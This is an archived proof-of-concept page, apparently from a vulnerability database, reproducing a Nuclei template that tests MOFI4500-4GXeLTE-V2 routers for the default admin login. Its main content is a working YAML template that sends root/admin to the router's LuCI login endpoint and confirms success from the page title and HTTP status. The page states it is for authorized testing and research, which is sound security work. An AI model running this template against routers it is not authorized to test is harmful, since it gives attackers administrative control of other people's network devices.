---
title: 'mofi4500-default-login: MOFI4500-4GXeLTE-V2 Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: mofi4500-default
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/mofi/mofi4500-default-login.yaml
biupoc_url: https://poc.biu.life/ti/tiADe420A9FbIG9hPf5R42vRJhy6scFXjpThH83EXKnfw14mzSplBmaNa0TUUU3UFgbVNdZpiCB1TQvkcltLiSeU2FrZ3xTx
references:
- https://router-network.com/mofi-network/mofi4500-4gxelte
- https://oliveip.freshdesk.com/support/solutions/articles/48000974175-mofi4500-4gxelte-v2-wifi-setup
- https://portforward.com/mofi-network/passwords/
- https://mofinetwork-firmware.s3.dualstack.us-east-1.amazonaws.com/MOFI4500_V3/MOFI4500_V2_V3_USER_MANUAL.pdf
- https://www.youtube.com/watch?v=vs5NAnyvMIQ
- https://www.192-168-1-1-ip.co/router/mofi-network/mofi4500-4gxelte-v2/8766/
- https://router-network.com/mofi-network-router-login
- https://www.cleancss.com/router-default/Mofi_Network/MOFI4500-4GXELTE
- https://www.snbforums.com/threads/router-mofi-4500-4gxelte-v2-sim2.46709/
- https://www.hardreset.info/devices/mofi-network/mofi-network-mofi4500-4gxelte-v2/faq/setup-router/setup-router/
- https://modem.tools/router/mofi-network/mofi4500-4gxelte-v2
- https://kpevo.zendesk.com/hc/en-us/articles/5702216454295-MOFI-4500-SSID-Password-Change
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/mofi/mofi4500-default-login.yaml
---

# mofi4500-default-login: MOFI4500-4GXeLTE-V2 Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tiADe420A9FbIG9hPf5R42vRJhy6scFXjpThH83EXKnfw14mzSplBmaNa0TUUU3UFgbVNdZpiCB1TQvkcltLiSeU2FrZ3xTx) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：mofi4500-default
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Mofi Network MOFI4500-4GXELTE wireless router default admin credentials were discovered.

## PoC

```yaml
id: mofi4500-default-login

info:
  name: MOFI4500-4GXeLTE-V2 Default Login
  author: pikpikcu
  severity: high
  description: Mofi Network MOFI4500-4GXELTE wireless router default admin credentials were discovered.
  reference:
    - https://www.cleancss.com/router-default/Mofi_Network/MOFI4500-4GXELTE
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: mofi,default-login,vuln

http:
  - raw:
      - |
        POST /cgi-bin/luci/ HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username=root&password=admin

    attack: pitchfork
    payloads:
      username:
        - root
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "MOFI4500 - General - LuCI"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100cefe575fa2570e2e4eae8237b59ab816e536395c3a9fce5cd78705874e0b1f66022012affa41b0001ab324ada7428b52adca99ec3bbf64cd5902939cab63899fefae:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mofi4500-default-login-mofi4500-4gxelte-v2-default-login.yaml`](../../pocs/2025/2025_mofi4500-default-login-mofi4500-4gxelte-v2-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/mofi/mofi4500-default-login.yaml
- https://router-network.com/mofi-network/mofi4500-4gxelte
- https://oliveip.freshdesk.com/support/solutions/articles/48000974175-mofi4500-4gxelte-v2-wifi-setup
- https://portforward.com/mofi-network/passwords/
- https://mofinetwork-firmware.s3.dualstack.us-east-1.amazonaws.com/MOFI4500_V3/MOFI4500_V2_V3_USER_MANUAL.pdf
- https://www.youtube.com/watch?v=vs5NAnyvMIQ
- https://www.192-168-1-1-ip.co/router/mofi-network/mofi4500-4gxelte-v2/8766/
- https://router-network.com/mofi-network-router-login
- https://www.cleancss.com/router-default/Mofi_Network/MOFI4500-4GXELTE
- https://www.snbforums.com/threads/router-mofi-4500-4gxelte-v2-sim2.46709/
- https://www.hardreset.info/devices/mofi-network/mofi-network-mofi4500-4gxelte-v2/faq/setup-router/setup-router/
- https://modem.tools/router/mofi-network/mofi4500-4gxelte-v2
- https://kpevo.zendesk.com/hc/en-us/articles/5702216454295-MOFI-4500-SSID-Password-Change
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/mofi/mofi4500-default-login.yaml
